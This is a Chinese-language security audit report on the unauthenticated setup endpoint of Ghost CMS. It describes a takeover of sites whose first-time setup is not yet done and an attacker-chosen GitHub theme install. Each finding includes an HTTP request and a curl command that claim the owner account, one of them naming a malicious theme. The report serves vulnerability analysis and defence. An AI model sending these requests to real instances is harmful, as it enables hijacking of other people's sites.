# 接口审计报告

## 1. 审计入口
- 审计函数：`api.authentication.setup`
- 路由/URL：`POST /ghost/api/admin/authentication/setup`
- 文件位置：`ghost/core/core/server/web/api/endpoints/admin/routes.js:290`
- 认证要求：公开接口，无后台认证；仅在站点尚未完成 setup 时允许执行

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求体 | `setup[0].name` | JSON Body | 字符串 | 是 | 用于创建 owner 用户 |
| 请求体 | `setup[0].email` | JSON Body | Email 字符串 | 是 | 用于创建 owner 用户 |
| 请求体 | `setup[0].password` | JSON Body | 字符串 | 是 | 用于创建 owner 用户 |
| 请求体 | `setup[0].blogTitle` | JSON Body | 字符串 | 是 | 写入设置 |
| 请求体 | `setup[0].theme` | JSON Body | 字符串 | 是 | 传入主题安装逻辑 |
| 请求体 | `setup[0].accentColor` | JSON Body | 字符串 | 是 | 写入设置 |
| 请求体 | `setup[0].description` | JSON Body | 字符串 | 是 | 写入设置 |

## 3. 数据流分析

1. 路由在 [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):290 注册为 `POST /ghost/api/admin/authentication/setup`，直接调用 `http(api.authentication.setup)`。
2. 该接口没有 `mw.authAdminApi`，因此是公开 setup 入口。
3. 业务逻辑位于 [ghost/core/core/server/api/endpoints/authentication.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/authentication.js):25 的 `setup`：
   - `auth.setup.assertSetupCompleted(false)()` 要求站点尚未完成 setup。
   - 从 `frame.data.setup[0]` 读取 `name/email/password/blogTitle/theme/accentColor/description`。
   - 调用 `auth.setup.setupUser(setupDetails)` 创建 owner。
   - 调用 `auth.setup.doFixtures(data)` 修改默认 fixture 内容。
   - 调用 `auth.setup.doProductAndNewsletter(data, api)`。
   - 调用 `auth.setup.installTheme(data, api)`。
   - 调用 `auth.setup.doSettings(data, api.settings)`。
   - 调用 `auth.setup.sendWelcomeEmail(...)`。
4. `assertSetupCompleted(false)` 位于 [ghost/core/core/server/services/auth/setup.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/auth/setup.js):40，底层只基于 `models.User.isSetup()` 判断是否已初始化。
5. `setupUser()` 位于同文件第 63 行，会读取当前 `Owner` 用户记录并调用 `models.User.setup(userData, ...)` 完成 owner 初始化。
6. `installTheme()` 位于同文件第 188 行附近：
   - 读取外部输入 `themeName`
   - 若非默认主题，则调用 `api.themes.install({source:'github', ref: themeName, context:{internal:true}})`
   - 随后调用 `api.themes.activate(...)`
7. 该接口的敏感操作点包括：
   - 创建站点 owner 账户
   - 写入站点设置
   - 基于外部输入安装 GitHub 主题
   - 激活主题

## 4. 漏洞列表

### 漏洞 1: 初始部署窗口内可被抢先初始化
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  该接口设计上就是“站点首次初始化入口”，且无需认证。如果实例暴露到公网但尚未完成 setup，任何先发起请求的人都可以创建 owner 账户并接管整个站点。这是典型的 bootstrap takeover 风险。
- 漏洞触发数据流：
  `POST /ghost/api/admin/authentication/setup`
  -> `assertSetupCompleted(false)`
  -> `setupUser(...)`
  -> 创建 owner
  -> 安装/激活主题
  -> 写入设置
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/authentication/setup HTTP/1.1
Host: target
Content-Type: application/json

{
  "setup": [{
    "name": "attacker",
    "email": "attacker@example.com",
    "password": "StrongPassw0rd!",
    "blogTitle": "owned",
    "theme": "tryghost/source",
    "accentColor": "#000000",
    "description": "owned"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i 'https://target/ghost/api/admin/authentication/setup' \
  -H 'Content-Type: application/json' \
  -d '{
    "setup": [{
      "name": "attacker",
      "email": "attacker@example.com",
      "password": "StrongPassw0rd!",
      "blogTitle": "owned",
      "theme": "tryghost/source",
      "accentColor": "#000000",
      "description": "owned"
    }]
  }'
```
- 影响：
  完整站点接管。
- 利用前提：
  目标实例已对外暴露，且尚未完成首次 setup。
- 现有防护：
  只有“站点未 setup 才可执行”的状态判断。
- 绕过/失败原因分析：
  一旦站点 setup 完成，后续请求会被拒绝；风险窗口主要存在于首次部署与自动化启动阶段。

### 漏洞 2: 未认证 setup 流程允许基于用户输入安装 GitHub 主题
- 结论：可能存在
- 漏洞等级：中
- 漏洞原理：
  `setup` 流程会读取外部输入 `theme`，并在未认证状态下调用 `api.themes.install({source:'github', ref: themeName})`。这意味着首次初始化不仅能创建 owner，还能触发远程主题下载与安装。如果部署方错误地将未初始化实例暴露到外网，攻击者可借此把站点直接初始化为带有攻击者控制主题的状态。
- 漏洞触发数据流：
  `POST /ghost/api/admin/authentication/setup`
  -> `frame.data.setup[0].theme`
  -> `auth.setup.installTheme`
  -> `api.themes.install({source:'github', ref: themeName})`
  -> `api.themes.activate(...)`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/authentication/setup HTTP/1.1
Host: target
Content-Type: application/json

{
  "setup": [{
    "name": "attacker",
    "email": "attacker@example.com",
    "password": "StrongPassw0rd!",
    "blogTitle": "owned",
    "theme": "attacker/malicious-theme"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i 'https://target/ghost/api/admin/authentication/setup' \
  -H 'Content-Type: application/json' \
  -d '{
    "setup": [{
      "name": "attacker",
      "email": "attacker@example.com",
      "password": "StrongPassw0rd!",
      "blogTitle": "owned",
      "theme": "attacker/malicious-theme"
    }]
  }'
```
- 影响：
  在首次接管场景下可直接植入恶意主题，放大持久化影响。
- 利用前提：
  与漏洞 1 相同，且主题来源/主题内容可被攻击者控制。
- 现有防护：
  主题安装过程本身有后续校验和限制，但该接口对 theme 输入源没有额外认证约束。
- 绕过/失败原因分析：
  若主题安装失败，setup 仍可能继续部分完成；需结合运行态验证最终落地效果。

## 5. 待验证点
- setup 请求体的 schema 对 `theme` 的允许值约束是否足够严格。
- 站点在 setup 过程中是否存在竞争条件，允许两个并发请求抢占 owner。
- `models.User.setup()` 是否带有额外幂等/锁保护。

## 6. 结论
该接口没有“实现错误”意义上的认证绕过，它本身就是公开初始化入口；但从攻击面看，它是最危险的部署窗口接口。若实例在未 setup 状态暴露公网，可被直接抢注接管，并且还能联动远程主题安装。
